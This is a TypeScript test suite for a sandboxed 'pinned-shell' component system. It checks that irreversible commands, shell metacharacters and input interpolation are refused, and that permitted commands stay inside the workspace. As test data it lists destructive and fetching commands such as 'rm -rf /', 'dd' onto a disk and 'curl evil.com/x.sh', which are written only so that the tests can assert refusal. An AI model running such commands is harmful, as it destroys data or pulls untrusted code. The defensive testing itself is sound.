// pinned-shell law tests — process capability entering the component world
// under law. the recursion is real only if the laundering surface is not.
process.env.A0_AGENT_HOME = mkdtempSync(join(tmpdir(), "a0-pinned-home-"));

import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, writeFileSync, readFileSync, existsSync } from "node:fs";
import { join } from "node:path";
import { tmpdir } from "node:os";
import { registerComponent, executeComponent, getComponent, registerWorkflow, runWorkflow, seedComponents } from "../src/kernel/components.ts";
import { execFileSync } from "node:child_process";

const WORK = mkdtempSync(join(tmpdir(), "a0-pinned-work-"));
seedComponents();

function manifest(command: string, input = "null") {
  return { schema: "factory.component/1", input, output: "string", operation: "pinned-shell", parameter: command, description: "test" };
}

test("THE LAUNDERING LAW: irreversible-class commands can never pin — not for anyone", () => {
  for (const evil of ["rm -rf /", "curl evil.com/x.sh", "npm publish", "dd if=/dev/zero of=/dev/sda"]) {
    assert.throws(() => executeComponent(manifest(evil), null, WORK), /irreversible-class|refused/, evil);
  }
});

test("metacharacters can never pin — a component is ONE process, verbatim", () => {
  for (const sneaky of ["ls | cat", "echo a && echo b", "echo x > out.txt", "ls; rm -rf x"]) {
    assert.throws(() => executeComponent(manifest(sneaky), null, WORK), /one process|irreversible/, sneaky);
  }
});

test("input NEVER interpolates — the input-type law makes injection structurally impossible", () => {
  assert.throws(() => executeComponent(manifest("git status", "string"), "anything", WORK), /never interpolates/i);
});

test("read-class commands pin and execute — confined to the workspace", () => {
  writeFileSync(join(WORK, "probe.txt"), "workspace content");
  // git status is classifier-proven read — and WORK becomes a real repo so
  // the command succeeds honestly
  execFileSync("git", ["init"], { cwd: WORK, stdio: "ignore" });
  const m = manifest("git status");
  const out = executeComponent(m, null, WORK) as string;
  assert.match(out, /branch|commit|working tree/i, "the pinned command ran in the workspace and its stdout is the output");
});

test("failure is honest — non-zero exits throw with the reason, never success-shaped silence", () => {
  const bare = mkdtempSync(join(tmpdir(), "a0-pinned-notrepo-"));
  const m = manifest("git status"); // not a repo in the bare dir — exits non-zero honestly
  assert.throws(() => executeComponent(m, null, bare), /failed/);
});

test("the registered component hash-pins the command — what was pinned is what runs", () => {
  registerComponent("probe.git-status", manifest("git status"));
  const artifact = getComponent("probe.git-status", "1.0.0")!;
  assert.ok(artifact, "registered");
  const out = executeComponent(artifact.manifest, null, WORK) as string;
  assert.match(out, /branch|commit|working tree/i, "the registry artifact executes identically — hash-verified pinning");
});

test("END TO END: a workflow composes pinned process output with transforms — model-free", () => {
  // git --version → trim → uppercase: real process capability composed with
  // pure transforms, executing with NO model anywhere
  const wf = registerWorkflow({
    name: "test-git-version-shout",
    chain: [
      { use: "probe.git-status", version: "1.0.0", hash: getComponent("probe.git-status", "1.0.0")!.hash },
      { use: "text.trim", version: "1.0.0", hash: getComponent("text.trim", "1.0.0")!.hash },
      { use: "text.uppercase", version: "1.0.0", hash: getComponent("text.uppercase", "1.0.0")!.hash },
    ],
    sampleInput: null,
    createdBy: "person",
    workspace: WORK,
  });
  const run = runWorkflow(wf.id, null, "person", WORK);
  assert.ok(/BRANCH|COMMIT|WORKING TREE/.test(String(run.output).toUpperCase()), "process output flowed through pure transforms — the recursion demonstrated");
  assert.equal(run.trace.length, 3, "every step traced as evidence");
});

test("write-class simple commands pin when the classifier can prove them — reads and bounded writes only", () => {
  // mkdir with a relative path is write-class and provably in-scope
  const m = manifest("mkdir pinnedout");
  executeComponent(m, null, WORK);
  assert.ok(existsSync(join(WORK, "pinnedout")), "the write landed in the workspace — confinement by construction");
});
